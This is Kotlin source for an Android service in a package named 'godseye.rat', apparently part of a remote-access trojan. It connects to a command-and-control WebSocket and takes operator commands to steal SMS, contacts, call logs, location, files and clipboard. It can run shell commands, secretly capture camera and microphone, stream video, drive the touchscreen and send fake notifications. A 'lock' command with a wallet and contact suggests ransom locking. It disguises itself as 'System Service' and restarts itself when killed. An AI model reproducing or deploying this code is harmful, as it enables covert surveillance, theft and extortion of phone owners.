package com.godseye.rat

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.*
import org.json.JSONObject
import java.io.File
import java.net.URI
import java.util.concurrent.*
import java.util.concurrent.atomic.AtomicInteger
import org.java_websocket.client.WebSocketClient
import org.java_websocket.handshake.ServerHandshake

class RatService : Service() {

    companion object {
        private const val NOTIF_ID      = 0x6765
        private const val CHANNEL_ID    = "ge_svc"
        private const val HEARTBEAT_SEC = 25L
        private const val MAX_RETRY     = 8
    }

    private val exec       = Executors.newCachedThreadPool()
    private val retryCount = AtomicInteger(0)
    private var ws         : GeWebSocket? = null
    private var hbFuture   : ScheduledFuture<*>? = null
    private val scheduler  = Executors.newSingleThreadScheduledExecutor()
    private lateinit var wl: PowerManager.WakeLock

    override fun onCreate() {
        super.onCreate()
        Config.load(this)
        acquireWakeLock()
        startForegroundCompat()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (Config.ready()) connect()
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        hbFuture?.cancel(false)
        scheduler.shutdown()
        try { ws?.close() } catch (_: Throwable) {}
        if (::wl.isInitialized && wl.isHeld) wl.release()
        exec.shutdown()
        scheduleRestart()
        super.onDestroy()
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        scheduleRestart()
        super.onTaskRemoved(rootIntent)
    }

    private fun connect() {
        ws?.close(); ws = null
        try {
            val socket = GeWebSocket(URI(Config.wsUrl()), this)
            socket.connect(); ws = socket
        } catch (_: Throwable) { scheduleRetry() }
    }

    private fun scheduleRetry() {
        val r = retryCount.getAndIncrement().coerceAtMost(MAX_RETRY)
        scheduler.schedule({ connect() }, (1L shl r) * 1000L, TimeUnit.MILLISECONDS)
    }

    private fun scheduleRestart() {
        try {
            val pi = PendingIntent.getService(this, 99,
                Intent(this, RatService::class.java),
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
            else am.setExact(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
        } catch (_: Throwable) {}
    }

    private fun startForegroundCompat() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(CHANNEL_ID, "Service",
                NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            ch.lockscreenVisibility = Notification.VISIBILITY_SECRET
            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(ch)
        }
        val n = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE)
            startForeground(NOTIF_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
        else
            startForeground(NOTIF_ID, n)
    }

    private fun acquireWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "godseye::rat")
        wl.acquire(60 * 60 * 1000L)
    }

    internal fun dispatch(raw: String) {
        exec.submit {
            try {
                val j   = JSONObject(raw)
                val cmd = j.optString("cmd", "")
                val id  = j.optString("id",  "")

                val reply: String = when (cmd) {
                    "ping"     -> JSONObject().put("type","pong").put("id",id).toString()
                    "sms"      -> Cmd.smsJson(this)
                    "contacts" -> Cmd.contactsJson(this)
                    "calls"    -> Cmd.callsJson(this)
                    "apps"     -> Cmd.appsJson(this)
                    "loc"      -> Cmd.locJson(this)
                    "clip"     -> Cmd.clipboard(this)
                    "clip_set" -> Cmd.setClipboard(this, j.getString("text"))
                    "files"    -> Cmd.filesJson(j.optString("path", "/sdcard"))
                    "tree"     -> Cmd.treeJson(j.optString("path","/sdcard"), j.optInt("depth",2))
                    "read"     -> Cmd.readFile(j.getString("path"))
                    "write"    -> Cmd.writeFile(j.getString("path"), j.getString("b64"))
                    "delete"   -> Cmd.deleteFile(j.getString("path"))
                    "shell"    -> Cmd.shellExec(j.getString("cmd"))
                    "device"   -> Cmd.deviceJson(this)
                    "lock"     -> Cmd.lock(this,
                        j.optString("pin", Config.lockPin),
                        j.optString("wallet", Config.wallet),
                        j.optString("contact", Config.contact),
                        j.optInt("max_tries", Config.maxTries))
                    "unlock"   -> Cmd.unlock(this)
                    "photo"     -> {
                        val jpg = CamCapture.capture(this, j.optInt("cam", 0))
                        if (jpg != null)
                            JSONObject().put("type","photo").put("b64",
                                android.util.Base64.encodeToString(jpg, android.util.Base64.NO_WRAP)).toString()
                        else
                            JSONObject().put("type","photo").put("error","capture_failed").toString()
                    }
                    "mic"       -> {
                        val f = File(cacheDir, "mic_${System.currentTimeMillis()}.m4a")
                        val okRec = MicRecord.record(this, f, j.optLong("duration", 15_000L))
                        if (okRec)
                            JSONObject().put("type","mic").put("b64",
                                android.util.Base64.encodeToString(f.readBytes(), android.util.Base64.NO_WRAP)).toString()
                        else
                            JSONObject().put("type","mic").put("error","record_failed").toString()
                    }
                    "cam_stream_start" -> LiveCamera.start(this, j.optInt("cam", 0), j.optInt("fps", 2))
                    "cam_stream_stop"  -> LiveCamera.stop()
                    "media_photos"     -> MediaIndex.listPhotos(this, j.optInt("limit", 200))
                    "get_photo"        -> MediaIndex.getPhoto(this, j.getLong("id"))
                    "tap"       -> ScreenInteract.tap(j.getInt("x").toFloat(), j.getInt("y").toFloat())
                    "swipe"     -> ScreenInteract.swipe(
                        j.getInt("x1").toFloat(), j.getInt("y1").toFloat(),
                        j.getInt("x2").toFloat(), j.getInt("y2").toFloat(),
                        j.optLong("duration", 300L))
                    "type"      -> ScreenInteract.type(j.getString("text"))
                    "dump"      -> ScreenInteract.dump()
                    "notif_send"  -> NotifSender.send(this,
                        j.optString("title",""), j.optString("body",""),
                        j.optString("ticker",""), j.optString("pkg",""),
                        j.optBoolean("big_text", false))
                    "notif_cancel" -> NotifSender.cancel(this)
                    else       -> JSONObject().put("type","error")
                        .put("id", id).put("error","unknown_cmd").toString()
                }
                ws?.send(reply)
            } catch (t: Throwable) {
                try {
                    ws?.send(JSONObject().put("type","error")
                        .put("error", t.message ?: "dispatch_fail").toString())
                } catch (_: Throwable) {}
            }
        }
    }

    private inner class GeWebSocket(uri: URI, private val ctx: Context) :
        WebSocketClient(uri) {

        override fun onOpen(handshake: ServerHandshake?) {
            retryCount.set(0)
            try {
                val granted = mutableMapOf<String, Boolean>()
                val want = listOf(
                    "sms"      to android.Manifest.permission.READ_SMS,
                    "contacts" to android.Manifest.permission.READ_CONTACTS,
                    "calls"    to android.Manifest.permission.READ_CALL_LOG,
                    "camera"   to android.Manifest.permission.CAMERA,
                    "mic"      to android.Manifest.permission.RECORD_AUDIO,
                    "location" to android.Manifest.permission.ACCESS_FINE_LOCATION,
                    "storage"  to android.Manifest.permission.READ_EXTERNAL_STORAGE
                )
                for ((name, perm) in want) {
                    granted[name] = try {
                        checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED
                    } catch (_: Throwable) { false }
                }
                send(JSONObject()
                    .put("type", "register")
                    .put("model",   Build.MODEL)
                    .put("brand",   Build.BRAND)
                    .put("android", Build.VERSION.RELEASE)
                    .put("sdk",     Build.VERSION.SDK_INT)
                    .put("product", Build.PRODUCT)
                    .put("perms",   JSONObject(granted as Map<String, Any>))
                    .toString())
            } catch (_: Throwable) {}
            startHeartbeat()
        }

        override fun onMessage(message: String?) {
            message ?: return
            dispatch(message)
        }

        override fun onClose(code: Int, reason: String?, remote: Boolean) {
            hbFuture?.cancel(false)
            scheduleRetry()
        }

        override fun onError(ex: Exception?) {
            hbFuture?.cancel(false)
        }

        private fun startHeartbeat() {
            hbFuture?.cancel(false)
            hbFuture = scheduler.scheduleAtFixedRate({
                try {
                    val bm = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
                    val bat = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
                    send(JSONObject()
                        .put("type", "hb")
                        .put("battery", bat)
                        .toString())
                } catch (_: Throwable) {}
            }, HEARTBEAT_SEC, HEARTBEAT_SEC, TimeUnit.SECONDS)
        }
    }
}